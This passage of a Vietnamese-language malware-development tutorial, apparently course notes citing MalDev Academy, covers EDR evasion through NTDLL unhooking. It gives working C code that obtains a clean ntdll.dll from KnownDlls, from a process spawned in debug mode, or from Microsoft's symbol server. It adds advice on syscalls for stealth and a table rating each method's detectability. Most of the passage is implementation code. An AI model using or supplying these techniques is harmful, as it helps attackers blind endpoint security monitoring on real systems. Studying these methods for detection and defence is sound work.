    PBYTE               pNtdllBuffer    = NULL;
    NTSTATUS            STATUS          = NULL;
    UNICODE_STRING      UniStr          = { 0 };
    OBJECT_ATTRIBUTES   ObjAtr          = { 0 };

    // Tạo UNICODE_STRING cho "\KnownDlls\ntdll.dll"
    UniStr.Buffer        = (PWSTR)NTDLL;
    UniStr.Length         = wcslen(NTDLL) * sizeof(WCHAR);
    UniStr.MaximumLength = UniStr.Length + sizeof(WCHAR);

    // Khởi tạo OBJECT_ATTRIBUTES
    InitializeObjectAttributes(&ObjAtr, &UniStr, OBJ_CASE_INSENSITIVE, NULL, NULL);

    // Lấy địa chỉ NtOpenSection
    fnNtOpenSection pNtOpenSection =
        (fnNtOpenSection)GetProcAddress(GetModuleHandle(L"NTDLL"), "NtOpenSection");

    // Mở section handle cho ntdll.dll từ KnownDlls
    STATUS = pNtOpenSection(&hSection, SECTION_MAP_READ, &ObjAtr);
    if (STATUS != 0x00) {
        printf("[!] NtOpenSection Failed With Error : 0x%0.8X \n", STATUS);
        goto _EndOfFunc;
    }

    // Map view of file vào bộ nhớ
    pNtdllBuffer = MapViewOfFile(hSection, FILE_MAP_READ, NULL, NULL, NULL);
    if (pNtdllBuffer == NULL) {
        printf("[!] MapViewOfFile Failed With Error : %d \n", GetLastError());
        goto _EndOfFunc;
    }

    *ppNtdllBuf = pNtdllBuffer;

_EndOfFunc:
    if (hSection)
        CloseHandle(hSection);
    if (*ppNtdllBuf == NULL)
        return FALSE;
    else
        return TRUE;
}
```

**Giải thích luồng hoạt động:**

```
┌───────────────────────────────────────────────┐
│ 1. Tạo UNICODE_STRING = "\KnownDlls\ntdll.dll" │
│                                                 │
│ 2. InitializeObjectAttributes(&ObjAtr)          │
│                                                 │
│ 3. GetProcAddress("NtOpenSection")              │
│    → Lấy địa chỉ hàm NtOpenSection từ ntdll    │
│                                                 │
│ 4. NtOpenSection(&hSection, SECTION_MAP_READ)   │
│    → Mở section object từ KnownDlls directory   │
│    → Nhận handle cho ntdll.dll sạch              │
│                                                 │
│ 5. MapViewOfFile(hSection, FILE_MAP_READ)       │
│    → Map ntdll.dll sạch vào address space        │
│    → Trả về base address của bản sạch            │
└───────────────────────────────────────────────┘
```

**Lưu ý quan trọng:** Offset `.text` section từ KnownDlls luôn là `IMAGE_SECTION_HEADER.VirtualAddress` (4096), tương tự như MapNtdllFromDisk. Trong `ReplaceNtdllTxtSection`, dùng `pSectionHeader[i].VirtualAddress` cho cả `pLocalNtdllTxt` và `pRemoteNtdllTxt`.

#### Putting It All Together

Sau khi lấy được ntdll.dll sạch từ KnownDlls, sử dụng `ReplaceNtdllTxtSection` giống hệt phương pháp From Disk. Chỉ khác: `pUnhookedNtdll` giờ là base address từ KnownDlls thay vì từ disk.

### Improving The Implementation

Tương tự From Disk, nên dùng direct/indirect syscalls thay vì WinAPIs để stealth hơn.

---

## 2.5 NTDLL Unhooking — From a Suspended Process

### 2.5.1 Giới thiệu

**Ý tưởng:** Khi tạo một process mới ở trạng thái **suspended** hoặc **debug**, Windows Loader chỉ load `ntdll.dll` vào process đó mà **chưa load các DLL khác** (bao gồm DLL của EDR). Do đó, `ntdll.dll` trong process suspended vẫn **sạch** — chưa bị hook.

```
Process bình thường:                 Process Suspended:
┌─────────────────┐                  ┌─────────────────┐
│ notepad.exe     │                  │ notepad.exe     │
├─────────────────┤                  ├─────────────────┤
│ ntdll.dll       │ ◄── HOOKED      │ ntdll.dll       │ ◄── CLEAN!
│ kernel32.dll    │                  │                 │ (chỉ có ntdll)
│ user32.dll      │                  │                 │
│ EDR.dll         │ ◄── Hook source │                 │
│ ...             │                  │                 │
└─────────────────┘                  └─────────────────┘
```

**Tại sao hoạt động?** EDR cài hook bằng cách inject DLL vào process đang chạy. Process ở trạng thái suspended/debug chưa được "tiếp tục" nên EDR chưa kịp inject.

### 2.5.2 Implementation

#### Getting The Required Information

**Quan trọng:** Tất cả DLL đều share cùng base address giữa các process. Nghĩa là:

```
Process A (DiskUnhooking.exe):
  ntdll.dll base = 0x00007FF8ABCD0000

Process B (notepad.exe — suspended):
  ntdll.dll base = 0x00007FF8ABCD0000  ◄── CÙNG base address!
```

→ Có thể dùng `FetchLocalNtdllBaseAddress()` để lấy base address ntdll, rồi dùng địa chỉ đó để đọc ntdll từ remote process.

**Tuy nhiên:** Cần biết **kích thước** của ntdll.dll để đọc. Dùng hàm `GetNtdllSizeFromBaseAddress`:

#### GetNtdllSizeFromBaseAddress

```c
SIZE_T GetNtdllSizeFromBaseAddress(IN PBYTE pNtdllModule) {

    PIMAGE_DOS_HEADER pImgDosHdr = (PIMAGE_DOS_HEADER)pNtdllModule;
    if (pImgDosHdr->e_magic != IMAGE_DOS_SIGNATURE)
        return NULL;

    PIMAGE_NT_HEADERS pImgNtHdrs = (PIMAGE_NT_HEADERS)(pNtdllModule +
        pImgDosHdr->e_lfanew);
    if (pImgNtHdrs->Signature != IMAGE_NT_SIGNATURE)
        return NULL;

    return pImgNtHdrs->OptionalHeader.SizeOfImage;
}
```

**Giải thích:** Parse PE headers của ntdll.dll local → đọc `OptionalHeader.SizeOfImage` → đây là kích thước toàn bộ image khi load vào memory.

#### ReadNtdllFromASuspendedProcess

```c
BOOL ReadNtdllFromASuspendedProcess(IN LPCSTR lpProcessName, OUT PVOID* ppNtdllBuf) {

    CHAR    cWinPath[MAX_PATH / 2]      = { 0 };
    CHAR    cProcessPath[MAX_PATH]      = { 0 };

    PVOID   pNtdllModule                = FetchLocalNtdllBaseAddress();
    PBYTE   pNtdllBuffer                = NULL;
    SIZE_T  sNtdllSize                  = NULL,
            sNumberOfBytesRead          = NULL;

    STARTUPINFO         Si              = { 0 };
    PROCESS_INFORMATION Pi              = { 0 };

    // Khởi tạo struct
    RtlSecureZeroMemory(&Si, sizeof(STARTUPINFO));
    RtlSecureZeroMemory(&Pi, sizeof(PROCESS_INFORMATION));
    Si.cb = sizeof(STARTUPINFO);

    // Lấy đường dẫn Windows directory
    if (GetWindowsDirectoryA(cWinPath, sizeof(cWinPath)) == 0) {
        printf("[!] GetWindowsDirectoryA Failed With Error : %d \n", GetLastError());
        goto _EndOfFunc;
    }

    // Tạo đường dẫn process (VD: C:\Windows\System32\notepad.exe)
    sprintf_s(cProcessPath, sizeof(cProcessPath), "%s\\System32\\%s",
        cWinPath, lpProcessName);

    // Tạo process với flag DEBUG_PROCESS
    if (!CreateProcessA(
        NULL,
        cProcessPath,
        NULL,
        NULL,
        FALSE,
        DEBUG_PROCESS,      // Thay thế cho CREATE_SUSPENDED
        NULL,
        NULL,
        &Si,
        &Pi)) {
        printf("[!] CreateProcessA Failed With Error : %d \n", GetLastError());
        goto _EndOfFunc;
    }

    // Lấy kích thước ntdll.dll
    sNtdllSize = GetNtdllSizeFromBaseAddress((PBYTE)pNtdllModule);
    if (!sNtdllSize)
        goto _EndOfFunc;

    // Cấp phát bộ nhớ
    pNtdllBuffer = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, sNtdllSize);
    if (!pNtdllBuffer)
        goto _EndOfFunc;

    // Đọc ntdll.dll từ remote process
    if (!ReadProcessMemory(Pi.hProcess, pNtdllModule, pNtdllBuffer, sNtdllSize,
        &sNumberOfBytesRead) || sNumberOfBytesRead != sNtdllSize) {
        printf("[!] ReadProcessMemory Failed With Error : %d \n", GetLastError());
        printf("[i] Read %d of %d Bytes \n", sNumberOfBytesRead, sNtdllSize);
        goto _EndOfFunc;
    }

    *ppNtdllBuf = pNtdllBuffer;

    // Terminate process con
    if (DebugActiveProcessStop(Pi.dwProcessId) && TerminateProcess(Pi.hProcess, 0)) {
        // process terminated successfully
    }

_EndOfFunc:
    if (Pi.hProcess)
        CloseHandle(Pi.hProcess);
    if (Pi.hThread)
        CloseHandle(Pi.hThread);
    if (*ppNtdllBuf == NULL)
        return FALSE;
    else
        return TRUE;
}
```

**Giải thích luồng hoạt động:**

```
┌─────────────────────────────────────────────────────────────┐
│          ReadNtdllFromASuspendedProcess Flow                 │
├─────────────────────────────────────────────────────────────┤
│                                                             │
│  1. FetchLocalNtdllBaseAddress()                            │
│     → Lấy base address ntdll local (= remote base)         │
│                                                             │
│  2. CreateProcessA("notepad.exe", DEBUG_PROCESS)            │
│     → Tạo process con ở trạng thái debug                   │
│     → ntdll.dll trong process con CHƯA bị hook              │
│                                                             │
│  3. GetNtdllSizeFromBaseAddress()                           │
│     → Lấy kích thước ntdll.dll cần đọc                     │
│                                                             │
│  4. HeapAlloc(sNtdllSize)                                   │
│     → Cấp phát buffer đủ chứa toàn bộ ntdll.dll            │
│                                                             │
│  5. ReadProcessMemory(Pi.hProcess, pNtdllModule, ...)       │
│     → Đọc ntdll.dll SẠCH từ process con vào buffer         │
│                                                             │
│  6. DebugActiveProcessStop() + TerminateProcess()           │
│     → Detach debugger rồi terminate process con             │
│     → PHẢI detach trước, không thể terminate khi đang debug │
│                                                             │
└─────────────────────────────────────────────────────────────┘
```

**Tại sao dùng `DEBUG_PROCESS` thay vì `CREATE_SUSPENDED`?**

| Flag | Ưu điểm | Nhược điểm |
|------|---------|------------|
| `CREATE_SUSPENDED` | Đơn giản | Cần `ResumeThread` để resume |
| `DEBUG_PROCESS` | Linh hoạt hơn | Cần `DebugActiveProcessStop` để detach |

Nếu dùng `CREATE_SUSPENDED`, thay `DebugActiveProcessStop` bằng `ResumeThread`.

**Lưu ý:** `TerminateProcess` sẽ **không hoạt động** nếu chưa gọi `DebugActiveProcessStop` trước — process không thể bị terminate khi vẫn đang được debug.

#### Putting It All Together

Offset `.text` section của ntdll đọc từ memory region = `IMAGE_SECTION_HEADER.VirtualAddress` (4096), giống phương pháp KnownDlls.

Sử dụng `ReplaceNtdllTxtSection` tương tự, với `pRemoteNtdllTxt` tính bằng `VirtualAddress`.

### Improving The Implementation

Nên dùng direct/indirect syscalls thay WinAPIs.

---

## 2.6 NTDLL Unhooking — From a Web Server

### 2.6.1 Giới thiệu

**Ý tưởng:** Tải ntdll.dll sạch từ internet (web server) thay vì từ máy local. Dùng **Winbindex** — trang web chứa hầu hết các phiên bản file hệ thống Windows.

**Tại sao không nhúng ntdll.dll sẵn vào binary?**
- Cần hỗ trợ nhiều phiên bản Windows → phải nhúng nhiều bản ntdll.dll
- Kích thước binary sẽ **tăng rất lớn**
- → Giải pháp: kiểm tra phiên bản ntdll trên máy local, tải đúng phiên bản từ web

### 2.6.2 Implementation

#### Winbindex

**Winbindex** (winbindex.m417z.com) là website chứa nhiều phiên bản file Windows (ntdll.dll, kernel32.dll, v.v.). Cho phép tìm kiếm và tải file theo phiên bản cụ thể.

#### Xác định URL Format của Winbindex

```
URL download ntdll.dll:
https://msdl.microsoft.com/download/symbols/ntdll.dll/<MODIFIED_PART>/ntdll.dll

                                    ┌───────────────────┐
                                    │   MODIFIED PART    │
                                    ├───────────────────┤
                                    │ 494079D61ee000     │
                                    │ ▲          ▲       │
                                    │ │          │       │
                     TimeDateStamp ─┘  SizeOfImage      │
                     (hex, 8 chars)    (hex)             │
                                    └───────────────────┘
```

**Cách xác định giá trị:**

| Thành phần | Nguồn | Ví dụ |
|------------|-------|-------|
| **TimeDateStamp** | `IMAGE_FILE_HEADER.TimeDateStamp` | `494079D6` (hex) = 1228962262 (decimal) |
| **SizeOfImage** | `IMAGE_OPTIONAL_HEADER.SizeOfImage` | `1ee000` (hex) = 2023424 (decimal) |

```
Cấu trúc URL hoàn chỉnh:
┌──────────────────────────────────────────────────────────────────┐
│ https://msdl.microsoft.com/download/symbols/ntdll.dll/           │
│                                                                  │
│    ┌──────────┐ ┌──────────┐                                     │
│    │494079D6  │ │1ee000    │  /ntdll.dll                         │
│    └────┬─────┘ └────┬─────┘                                     │
│         │            │                                           │
│  IMAGE_FILE_HEADER   IMAGE_OPTIONAL_HEADER                       │
│  .TimeDateStamp      .SizeOfImage                                │
│  (hex, uppercase)    (hex, lowercase)                            │
└──────────────────────────────────────────────────────────────────┘
```

#### ReadNtdllFromServer Function

```c
#define FIXED_URL   L"https://msdl.microsoft.com/download/symbols/ntdll.dll/"

PVOID FetchLocalNtdllBaseAddress() {
#ifdef _WIN64
    PPEB pPeb = (PPEB)__readgsqword(0x60);
#elif _WIN32
    PPEB pPeb = (PPEB)__readfsdword(0x30);
#endif // _WIN64

    // ntdll.dll = 2nd image in list
    PLDR_DATA_TABLE_ENTRY pLdr = (PLDR_DATA_TABLE_ENTRY)((PBYTE)pPeb->Ldr->
        InMemoryOrderModuleList.Flink->Flink - 0x10);

    return pLdr->DllBase;
}

BOOL ReadNtdllFromServer(OUT PVOID* ppNtdllBuf) {

    PBYTE   pNtdllModule    = (PBYTE)FetchLocalNtdllBaseAddress();
    PVOID   pNtdllBuffer    = NULL;
    SIZE_T  sNtdllSize      = NULL;
    WCHAR   szFullUrl [MAX_PATH] = { 0 };

    // Lấy DOS header của ntdll local
    PIMAGE_DOS_HEADER pImgDosHdr = (PIMAGE_DOS_HEADER)pNtdllModule;
    if (pImgDosHdr->e_magic != IMAGE_DOS_SIGNATURE)
        return NULL;

    // Lấy NT headers
    PIMAGE_NT_HEADERS pImgNtHdrs = (PIMAGE_NT_HEADERS)(pNtdllModule +
        pImgDosHdr->e_lfanew);
    if (pImgNtHdrs->Signature != IMAGE_NT_SIGNATURE)
        return NULL;

    // Tạo URL download
    wsprintfW(szFullUrl, L"%s%0.8X%0.4X/ntdll.dll", FIXED_URL,
        pImgNtHdrs->FileHeader.TimeDateStamp,
        pImgNtHdrs->OptionalHeader.SizeOfImage);

    // Tải file từ URL
    if (!GetPayloadFromUrl(szFullUrl, &pNtdllBuffer, &sNtdllSize))
        return FALSE;

    *ppNtdllBuf = pNtdllBuffer;

    return TRUE;
}
```

**Giải thích:**
- Parse PE headers của ntdll local → lấy `TimeDateStamp` + `SizeOfImage`
- `wsprintfW`: Tạo URL download với format `%0.8X` (hex 8 ký tự) và `%0.4X` (hex)
- Gọi `GetPayloadFromUrl` để tải file

#### GetPayloadFromUrl — Tải file từ Web

```c
BOOL GetPayloadFromUrl(IN LPCWSTR szUrl, OUT PVOID* pNtdllBuffer, OUT PSIZE_T sNtdllSize) {

    BOOL        bSTATE          = TRUE;
    HINTERNET   hInternet       = NULL,
                hInternetFile   = NULL;
    DWORD       dwBytesRead     = NULL;
    SIZE_T      sSize           = NULL;    // Total size counter
    PBYTE       pBytes          = NULL,    // Total heap buffer
                pTmpBytes       = NULL;    // Temp buffer (1024 bytes)

    // Mở internet session
    hInternet = InternetOpenW(L"MalDevAcademy", NULL, NULL, NULL, NULL);
    if (hInternet == NULL) {
        printf("[!] InternetOpenW Failed With Error : %d \n", GetLastError());
        bSTATE = FALSE; goto _EndOfFunction;
    }

    // Mở URL
    hInternetFile = InternetOpenUrlW(hInternet, szUrl, NULL, NULL,
        INTERNET_FLAG_HYPERLINK | INTERNET_FLAG_IGNORE_CERT_DATE_INVALID, NULL);
    if (hInternetFile == NULL) {
        printf("[!] InternetOpenUrlW Failed With Error : %d \n", GetLastError());
        bSTATE = FALSE; goto _EndOfFunction;
    }

    // Cấp phát temp buffer 1024 bytes
    pTmpBytes = (PBYTE)LocalAlloc(LPTR, 1024);
    if (pTmpBytes == NULL) {
        bSTATE = FALSE; goto _EndOfFunction;
    }

    // Đọc file theo chunks 1024 bytes
    while (TRUE) {

        // Đọc 1024 bytes
        if (!InternetReadFile(hInternetFile, pTmpBytes, 1024, &dwBytesRead)) {
            printf("[!] InternetReadFile Failed With Error : %d \n", GetLastError());
            bSTATE = FALSE; goto _EndOfFunction;
        }

        // Cập nhật tổng kích thước
        sSize += dwBytesRead;

        // Cấp phát/mở rộng buffer tổng
        if (pBytes == NULL)
            pBytes = (PBYTE)LocalAlloc(LPTR, dwBytesRead);
        else
            pBytes = (PBYTE)LocalReAlloc(pBytes, sSize, LMEM_MOVEABLE | LMEM_ZEROINIT);

        if (pBytes == NULL) {
            bSTATE = FALSE; goto _EndOfFunction;
        }

        // Nối temp buffer vào cuối buffer tổng
        memcpy((PVOID)(pBytes + (sSize - dwBytesRead)), pTmpBytes, dwBytesRead);

        // Xóa temp buffer
        memset(pTmpBytes, '\0', dwBytesRead);

        // Nếu đọc < 1024 bytes → đã hết file
        if (dwBytesRead < 1024) {
            break;
        }
    }

    // Lưu kết quả
    *pNtdllBuffer = pBytes;
    *sNtdllSize   = sSize;

_EndOfFunction:
    if (hInternet)
        InternetCloseHandle(hInternet);
    if (hInternetFile)
        InternetCloseHandle(hInternetFile);
    if (hInternet)
        InternetSetOptionW(NULL, INTERNET_OPTION_SETTINGS_CHANGED, NULL, 0);
    if (pTmpBytes)
        LocalFree(pTmpBytes);
    return bSTATE;
}
```

```
Luồng GetPayloadFromUrl:
┌────────────────────────────────────────────────────┐
│ InternetOpenW("MalDevAcademy")                      │
│   → Khởi tạo WinINet session                       │
│                                                    │
│ InternetOpenUrlW(szUrl)                             │
│   → Mở kết nối tới URL Winbindex                   │
│                                                    │
│ while (TRUE):                                       │
│   InternetReadFile(1024 bytes) ──┐                  │
│                                  │                  │
│   sSize += dwBytesRead           │ Lặp lại          │
│   LocalReAlloc(pBytes, sSize)    │ cho đến           │
│   memcpy(pBytes + offset, tmp)   │ khi hết file     │
│                                  │                  │
│   if (dwBytesRead < 1024) break ─┘                  │
│                                                    │
│ *pNtdllBuffer = pBytes                              │
│ *sNtdllSize   = sSize                               │
└────────────────────────────────────────────────────┘
```

**WinINet APIs sử dụng:**

| API | Chức năng |
|-----|-----------|
| `InternetOpenW` | Khởi tạo session WinINet |
| `InternetOpenUrlW` | Mở URL để đọc |
| `InternetReadFile` | Đọc dữ liệu từ URL theo chunks |
| `InternetCloseHandle` | Đóng handle |
| `InternetSetOptionW` | Reset settings |

#### Putting It All Together

Ntdll.dll được **đọc (read)** từ web server, nên offset `.text` section **có thể là 1024 hoặc 4096**. Hàm `ReplaceNtdllTxtSection` cần có logic xử lý edge case (cộng thêm 3072 nếu offset thực tế là 4096).

### Risk Consideration — Rủi ro

> ⚠️ **Phương pháp Web Server có rủi ro đặc biệt:**
> - Sử dụng **WinINet APIs** (`InternetOpenW`, `InternetOpenUrlW`, `InternetReadFile`)
> - WinINet cần load thêm nhiều DLL: `wininet.dll`, `winhttp.dll`, `sechost.dll`, v.v.
> - Các DLL này được load bằng `LoadLibrary` và `LdrLoadDll` — **có thể bị hook**
> - → EDR có thể phát hiện thông qua các hàm load DLL này
> - → Lộ thiết kế bên trong của implementation

---

## Bảng tổng hợp so sánh 4 phương pháp

```
┌──────────────────┬──────────────────┬──────────────────┬──────────────────┐
│   From Disk      │  From KnownDlls  │  From Suspended  │  From Web Server │
├──────────────────┼──────────────────┼──────────────────┼──────────────────┤
│ Nguồn:           │ Nguồn:           │ Nguồn:           │ Nguồn:           │
│ C:\Windows\      │ \KnownDlls\      │ Process con      │ Winbindex        │
│ System32\        │ ntdll.dll        │ suspended/debug  │ (web server)     │
│ ntdll.dll        │                  │                  │                  │
├──────────────────┼──────────────────┼──────────────────┼──────────────────┤
│ API chính:       │ API chính:       │ API chính:       │ API chính:       │
│ CreateFileA      │ NtOpenSection    │ CreateProcessA   │ InternetOpenW    │
│ ReadFile /       │ MapViewOfFile    │ ReadProcess-     │ InternetOpenUrlW │
│ CreateFileMapping│                  │   Memory         │ InternetReadFile │
├──────────────────┼──────────────────┼──────────────────┼──────────────────┤
│ Offset .text:    │ Offset .text:    │ Offset .text:    │ Offset .text:    │
│ Read: 1024/4096  │ VirtualAddress   │ VirtualAddress   │ 1024/4096        │
│ Map: VirtualAddr │ (4096)           │ (4096)           │ (cần edge case)  │
├──────────────────┼──────────────────┼──────────────────┼──────────────────┤
│ Độ stealth:      │ Độ stealth:      │ Độ stealth:      │ Độ stealth:      │
│ THẤP             │ TRUNG BÌNH       │ CAO              │ TRUNG BÌNH       │
│ (dễ bị detect)   │ (ít phổ biến)    │ (khó detect)     │ (WinINet lộ)     │
├──────────────────┼──────────────────┼──────────────────┼──────────────────┤
│ Rủi ro:          │ Rủi ro:          │ Rủi ro:          │ Rủi ro:          │
│ Heuristic sigs   │ Thấp hơn disk    │ Tạo process con  │ Load DLL qua     │
│ phát triển nhiều │                  │ có thể bị detect │ LoadLibrary      │
│ cho cách này     │                  │                  │ bị hook          │
└──────────────────┴──────────────────┴──────────────────┴──────────────────┘
```

---

## Tham khảo

- **CCD-B Training Program** — Module 05: Basic Evasion Strategies for EDR
- MalDev Academy
- Microsoft Documentation: `NtOpenSection`, `CreateFileMappingA`, `SEC_IMAGE_NO_EXECUTE`
- Winbindex: https://winbindex.m417z.com
